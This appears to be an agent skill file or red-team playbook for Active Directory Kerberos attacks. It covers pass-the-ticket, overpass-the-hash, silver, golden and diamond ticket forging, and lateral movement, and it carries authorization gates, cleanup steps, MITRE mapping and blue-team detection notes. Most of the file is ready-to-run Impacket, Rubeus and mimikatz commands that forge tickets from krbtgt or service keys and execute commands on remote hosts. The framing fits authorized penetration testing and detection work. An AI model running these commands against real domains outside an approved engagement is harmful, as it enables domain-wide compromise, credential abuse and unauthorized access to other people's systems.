---
name: ad-ticket-forgery-lateral-movement
description: >
  Active Directory Kerberos ticket use and forging workflow for authorized
  internal assessments: pass-the-ticket, overpass-the-hash/pass-the-key,
  ccache/kirbi handling, silver/golden/diamond tickets, Impacket/Rubeus
  commands, minimal lateral-movement proof, cleanup, evidence, OPSEC, and
  blue-team detections.
  Triggers: pass the ticket, PTT, overpass the hash, pass the key, getTGT.py,
  getST.py, KRB5CCNAME, Rubeus ptt, Rubeus asktgt, ticketer.py, silver ticket,
  golden ticket, diamond ticket, krbtgt, Kerberos lateral movement.
version: 1.0.0
action_class: active_attack
gate_required: soft
maturity_level: practical_v1
review_status: peer_reviewed
---
# AD Ticket Forgery and Lateral Movement

Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed..
## Philosophy
Kerberos tickets are **authorization-bearing credentials**, not disposable shell tokens. Passing an existing ticket, deriving a TGT from a hash/key, or forging a TGS/TGT can prove real AD impact with little online activity, but mishandling ticket material can create domain-wide risk.
Operator rules:
1. **Authorized internal only.** Confirm RoE names Kerberos ticket testing, proof depth, target hosts/services, and secret retention.
2. **Separate use from forgery.** Pass-the-ticket is lower risk than minting tickets; silver/golden/diamond tickets require explicit gates.
3. **Smallest proof wins.** One `whoami`, share listing, or WinRM command is usually enough.
4. **Protect key material.** ccache, kirbi, NTLM hashes, AES keys, service keys, and `krbtgt` material are secrets.
5. **Use FQDNs and time sync.** Kerberos depends on SPNs, DNS, realm names, and clock skew.
Use after `ad-methodology-enum`, `ad-delegation-abuse`, `ad-dcsync-replication`, `ad-kerberoasting`, or `adcs-abuse` produces an approved ticket, hash/key, certificate-derived TGT, or ticket-forgery objective.
---
## Phase 0 — Scope, Hard Gates, and Workspace
```bash
mkdir -p ad-ticket/{tickets,keys,raw,evidence,cleanup,notes}
chmod 700 ad-ticket ad-ticket/tickets ad-ticket/keys
cat > ad-ticket/notes/context.txt <<'EOF'
Engagement: <CLIENT>
Domain/realm: <DOMAIN.FQDN> / <DOMAIN>
DC: <DC_FQDN_OR_IP>
Approved principal(s): <DOMAIN\\user|svc|computer$>
Approved target service(s): <cifs|host|http|wsman|mssqlsvc|ldap>
Approved proof: <klist|share-list|whoami|single-command|shell>
High-risk allowed: <none|silver|golden|diamond>
EOF
```
Hard gates:
- **PTT / OPTH/PTK**: approved principal and target services are named.
- **Silver ticket**: service/computer key use and exact SPN are approved.
- **Golden ticket**: `krbtgt` material use, impersonated identity, groups/SIDs, lifetime, and proof target are approved.
- **Diamond ticket**: all golden-ticket approvals plus permission to request/modify a legitimate TGT.
- **Secret acquisition** (DCSync, LSASS, NTDS) is not performed here; route to the appropriate skill.
---
## Phase 1 — Kerberos Preflight
```bash
export DOMAIN='corp.example.local'
export REALM='CORP.EXAMPLE.LOCAL'
export DC_IP='10.0.0.10'
export DC_FQDN='dc01.corp.example.local'
export TARGET='ws01.corp.example.local'
ntpdate -q "$DC_FQDN" || chronyc sources -v
getent hosts "$DC_FQDN" "$TARGET"
```
```powershell
nltest /dsgetdc:corp.example.local
w32tm /query /status
klist
Get-ADDomain | Select DNSRoot,NetBIOSName,DomainSID,KerberosPolicy
Get-ADUser <USER> -Properties objectSid,primaryGroupID,memberOf
Get-ADComputer <TARGET_HOST> -Properties servicePrincipalName,msDS-SupportedEncryptionTypes
```
Rules: use FQDNs, keep realm naming consistent, sync time before blaming credentials, and capture domain SID/RIDs before forged-ticket work.
---
## Phase 2 — Ticket and Cache Handling
Treat ticket files like passwords.
```bash
klist -c ad-ticket/tickets/user.ccache
export KRB5CCNAME=$PWD/ad-ticket/tickets/user.ccache
klist
python3 ticket_converter.py user.kirbi ad-ticket/tickets/user.ccache
python3 ticket_converter.py ad-ticket/tickets/user.ccache ad-ticket/tickets/user.kirbi
chmod 600 ad-ticket/tickets/*
```
```powershell
klist
klist purge
runas /netonly /user:CORP\placeholder cmd.exe
```
Document provenance for every ticket: source, principal, service/realm, lifetime, extraction/request command, hash/key used, and authorization reference. Do not upload raw `.ccache`, `.kirbi`, or base64 tickets to normal report systems.
---
## Phase 3 — Pass-the-Ticket (Existing TGT/TGS)
Use when you already have an authorized ticket file. This does not require the account password.
### Linux / Impacket
```bash
export KRB5CCNAME=$PWD/ad-ticket/tickets/approved_user.ccache
klist
smbclient -k //$TARGET/C$ -c 'pwd;ls' | tee ad-ticket/evidence/smb_cifs_ptt.txt
psexec.py -k -no-pass "$DOMAIN/approved.user@$TARGET" 'whoami' \
  2>&1 | tee ad-ticket/evidence/psexec_ptt_whoami.txt
wmiexec.py -k -no-pass "$DOMAIN/approved.user@$TARGET" 'whoami' \
  2>&1 | tee ad-ticket/evidence/wmiexec_ptt_whoami.txt
```
### Windows / Rubeus
```powershell
.\Rubeus.exe ptt /ticket:approved_user.kirbi
klist
cmd /c dir \\ws01.corp.example.local\C$
.\PsExec.exe -accepteula \\ws01.corp.example.local cmd /c whoami
```
Stop after the approved proof. If a shell opens, run only the agreed command, capture evidence, and exit.
---
## Phase 4 — Overpass-the-Hash / Pass-the-Key
OPTH/PTK uses an NTLM hash or AES key to request a real TGT from the KDC. Prefer AES where available.
### Linux / Impacket
```bash
# NTLM/RC4 path only when RC4 is allowed and approved.
getTGT.py -dc-ip "$DC_IP" "$DOMAIN/approved.user" -hashes :<NTLM_HASH> \
  -save -outputfile ad-ticket/tickets/approved_user
# AES path preferred in modern domains.
getTGT.py -dc-ip "$DC_IP" "$DOMAIN/approved.user" -aesKey <AES256_HEX> \
  -save -outputfile ad-ticket/tickets/approved_user_aes
export KRB5CCNAME=$PWD/ad-ticket/tickets/approved_user_aes.ccache
getST.py -k -no-pass -dc-ip "$DC_IP" -spn cifs/$TARGET "$DOMAIN/approved.user" \
  -save -outputfile ad-ticket/tickets/cifs_$TARGET
psexec.py -k -no-pass "$DOMAIN/approved.user@$TARGET" 'whoami'
```
### Windows / Rubeus
```powershell
.\Rubeus.exe asktgt /user:approved.user /domain:corp.example.local /aes256:<AES256_HEX> /opsec /ptt /nowrap
.\Rubeus.exe asktgt /user:approved.user /domain:corp.example.local /rc4:<NTLM_HASH> /ptt /nowrap
.\Rubeus.exe asktgs /service:cifs/ws01.corp.example.local /ptt /nowrap
klist
```
Event ID 4768 is expected for `asktgt`/`getTGT.py`; RC4 (`0x17`) stands out in AES-normal domains.
---
## Phase 5 — Silver Ticket (Service-Specific Forged TGS)
Silver tickets forge a TGS using the target service account key. They are scoped to a service/SPN, e.g., `cifs/ws01`, `host/ws01`, `http/ws01`, `wsman/ws01`, `MSSQLSvc/sql01:1433`, or `ldap/dc01`.
Preconditions: exact SPN and target are in scope; current service/computer AES key or NTLM hash is approved; impersonated claims are plausible and minimal; lifetime is bounded.
### Linux / ticketer.py
```bash
ticketer.py -aesKey <SERVICE_AES256_HEX> -domain-sid <DOMAIN_SID> \
  -domain "$DOMAIN" -spn cifs/$TARGET -duration 480 approved.admin
mv approved.admin.ccache ad-ticket/tickets/silver_cifs_${TARGET}.ccache
export KRB5CCNAME=$PWD/ad-ticket/tickets/silver_cifs_${TARGET}.ccache
smbclient -k //$TARGET/C$ -c 'pwd' | tee ad-ticket/evidence/silver_cifs_pwd.txt
```
### Windows
```powershell
mimikatz.exe "kerberos::golden /domain:corp.example.local /sid:<DOMAIN_SID> /user:approved.admin /aes256:<SERVICE_AES256_HEX> /service:cifs /target:ws01.corp.example.local /endin:480 /ptt" "exit"
klist
cmd /c dir \\ws01.corp.example.local\C$
```
Service mapping: SMB/PsExec/share access = `cifs`; WMI/scheduled tasks = `host` + `rpcss`; WinRM = `http`/`wsman`/`host`; LDAP/DC operations = `ldap` on a DC. Do not use LDAP tickets for DCSync without `ad-dcsync-replication` approval.
---
## Phase 6 — Golden Ticket (Hard Gate)
A golden ticket is a forged TGT signed with the domain `krbtgt` key. This is a domain-compromise proof, not routine movement.
Additional hard gate: approved `krbtgt` material; approved impersonated identity/RID/groups/ExtraSIDs; AES preferred; no default 10-year lifetime; cleanup and staged `krbtgt` rotation guidance.
```bash
ticketer.py -aesKey <KRBTGT_AES256_HEX> -domain-sid <DOMAIN_SID> \
  -domain "$DOMAIN" -user-id 500 -groups 512,513,518,519 -duration 480 approved.admin
mv approved.admin.ccache ad-ticket/tickets/golden_approved_admin.ccache
export KRB5CCNAME=$PWD/ad-ticket/tickets/golden_approved_admin.ccache
klist | tee ad-ticket/evidence/golden_klist.txt
wmiexec.py -k -no-pass "$DOMAIN/approved.admin@$TARGET" 'whoami /groups' \
  2>&1 | tee ad-ticket/evidence/golden_whoami_groups.txt
```
```powershell
.\Rubeus.exe golden /aes256:<KRBTGT_AES256_HEX> /user:approved.admin /domain:corp.example.local /sid:<DOMAIN_SID> /id:500 /groups:512,513,518,519 /endin:480 /ptt /ldap /nowrap /printcmd
mimikatz.exe "kerberos::golden /user:approved.admin /domain:corp.example.local /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES256_HEX> /id:500 /groups:512,513,518,519 /endin:480 /renewmax:10080 /ptt" "exit"
```
Do not include impossible group memberships, unnecessary `Enterprise Admins`, broad ExtraSIDs, or long lifetimes merely to prove impact.
---
## Phase 7 — Diamond Ticket (Hard Gate)
A diamond ticket starts from a legitimate DC-issued TGT, decrypts/modifies it with the `krbtgt` key, and re-signs it. It can reduce obvious golden-ticket indicators but is still a forged TGT using trust-root material.
Preconditions are the same as golden tickets, plus an approved legitimate TGT source (`/tgtdeleg`, controlled user's TGT, or exported ticket), LDAP-populated PAC fields where possible, and plausible identity/group choices.
```powershell
Get-ADUser approved.admin -Properties objectSid,memberOf,primaryGroupID | Select SamAccountName,ObjectSid,PrimaryGroupID,MemberOf
.\Rubeus.exe diamond /tgtdeleg \
  /ticketuser:approved.admin /ticketuserid:<RID> \
  /groups:512,513 /krbkey:<KRBTGT_AES256_HEX> \
  /ldap /opsec /ptt /nowrap
klist
cmd /c whoami /groups
```
Service-ticket recutting requires the service key:
```powershell
.\Rubeus.exe diamond /ticket:<BASE64_TGT_OR_KRB_CRED> \
  /service:cifs/ws01.corp.example.local /servicekey:<SERVICE_AES256_HEX> \
  /ticketuser:approved.admin /ticketuserid:<RID> /ldap /opsec /ptt /nowrap
```
Diamond tickets still expose PAC/group anomalies and unusual request sequences. Use only when the assessment objective is ticket-forgery coverage.
---
## Phase 8 — Minimal Lateral-Movement Proof
Pick the least invasive proof matching the service ticket.
```bash
smbclient -k //$TARGET/C$ -c 'pwd;ls Windows\\Temp' | tee ad-ticket/evidence/share_list.txt
wmiexec.py -k -no-pass "$DOMAIN/<USER>@$TARGET" 'hostname && whoami' \
  | tee ad-ticket/evidence/wmi_hostname_whoami.txt
psexec.py -k -no-pass "$DOMAIN/<USER>@$TARGET" 'cmd /c whoami' \
  | tee ad-ticket/evidence/psexec_whoami.txt
```
```powershell
cmd /c dir \\ws01.corp.example.local\C$
Invoke-Command -ComputerName ws01.corp.example.local -ScriptBlock { hostname; whoami }
wmic /node:ws01.corp.example.local process call create "cmd /c whoami > C:\Windows\Temp\ad-ticket-proof.txt"
```
Avoid payload upload, service creation, registry changes, scheduled tasks, or DCSync unless separately authorized. If tooling creates a temporary service, record its name and remove/verify cleanup.
---
## Phase 9 — Cleanup, Evidence, and Reporting
```bash
klist | tee ad-ticket/evidence/final_klist.txt
sha256sum ad-ticket/tickets/* ad-ticket/keys/* 2>/dev/null | tee ad-ticket/evidence/secret_artifact_sha256.txt
unset KRB5CCNAME
kdestroy 2>/dev/null || true
```
```powershell
klist
klist purge
sc.exe \\ws01.corp.example.local query | findstr /i "psexesvc test proof"
```
Evidence checklist:
- Authorization note and hard-gate decision for ticket type.
- Domain SID/realm, target SPN, impersonated principal, requested lifetime, and tool versions.
- Redacted commands with hashes/keys/tickets replaced by `<REDACTED>`.
- `klist` metadata, target access proof, command output, and timestamps.
- SHA256 of raw ticket/key artifacts stored in protected storage.
- Cleanup proof and, if `krbtgt` material was used, a staged `krbtgt` rotation recommendation.
---
## MITRE ATT&CK Mapping
- **T1550.003 — Use Alternate Authentication Material: Pass the Ticket**: inject or present Kerberos tickets instead of passwords.
- **T1550.002 — Use Alternate Authentication Material: Pass the Hash**: OPTH/PTK derives Kerberos tickets from NTLM/AES key material.
- **T1558.001 — Steal or Forge Kerberos Tickets: Golden Ticket**: forge TGTs with `krbtgt` material, including diamond-style modified TGTs.
- **T1558.002 — Steal or Forge Kerberos Tickets: Silver Ticket**: forge service tickets with service account keys.
- **T1021.002 — Remote Services: SMB/Windows Admin Shares**: PsExec/share proof using CIFS tickets.
- **T1021.006 — Remote Services: Windows Remote Management**: WinRM/PowerShell Remoting proof.
- **T1047 — Windows Management Instrumentation**: WMI execution proof using HOST/RPCSS-compatible access.
---
## Pitfalls
- Using IP addresses instead of FQDNs and accidentally testing NTLM instead of Kerberos.
- Forgetting `KRB5CCNAME` or injecting tickets into the wrong Windows logon session.
- Forging RC4 tickets in AES-only domains; prefer AES keys for `asktgt`, silver, golden, and diamond tickets.
- Letting tools create default 10-year tickets; set realistic `endin`, `duration`, and `renewmax` values.
- Choosing the wrong SPN: `cifs` for shares, `host`/`rpcss` for WMI, `http`/`wsman` for WinRM, `ldap` for LDAP.
- Using stale computer/gMSA keys after rotation and misreading `KRB_AP_ERR_MODIFIED`.
- Claiming golden/diamond impact without recording domain SID, key provenance, impersonated RID/groups, and proof target.
- Running DCSync with an LDAP silver ticket without separate DCSync authorization.
- Leaving ticket/key files in world-readable directories, shell history, screenshots, or chat logs.
---
## OPSEC Notes
- `getTGT.py`/Rubeus `asktgt` create AS-REQ Event ID 4768; `getST.py`/`asktgs` create TGS Event ID 4769.
- Pass-the-ticket and silver-ticket presentation may create service-side 4624/4672 without matching DC-side AS/TGS flow.
- Golden tickets often surface as 4769 without preceding 4768, abnormal PAC/group data, unusual lifetimes, or privileged logons from odd hosts.
- Diamond tickets reduce some golden-ticket heuristics but still expose PAC inconsistency, unusual U2U/tgtdeleg patterns, or suspicious privileged logons.
- Rubeus, Mimikatz, Impacket `psexec.py`/`wmiexec.py`, and remote service creation are heavily monitored.
- Use one source host, one target, one command, and named test identities when the objective is proof rather than stealth.
- Store raw ccache/kirbi/key material under encrypted/restricted paths; hash artifacts for chain of custody.
---
## Detection Note (Blue Team)
Hunt ticket abuse by correlating Kerberos, logon, and endpoint telemetry:
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4768,4769,4624,4672} -MaxEvents 5000 |
  Where-Object { $_.Message -match 'Ticket Encryption Type|Logon Type:\s+3|Special privileges' } |
  Select TimeCreated,Id,ProviderName,Message
```
High-value alerts: 4769 service use with no nearby 4768 for the same account/client; RC4 (`0x17`) in AES-normal domains; 4624 type 3 / 4672 privileged logons from unusual workstations; service-side logons without matching KDC TGS issuance; abnormal lifetimes, group RIDs, ExtraSIDs, impossible PAC attributes; and Rubeus/Mimikatz/Impacket process telemetry, temporary services, WMI process creation, or WinRM sessions.
Hardening priorities: enforce AES and reduce RC4, protect `krbtgt` and service account keys, rotate exposed service/computer/gMSA secrets, monitor privileged SPN usage, tier admin workstations, disable unnecessary admin shares/WinRM, and perform two staged `krbtgt` rotations if `krbtgt` material was accessed or used.
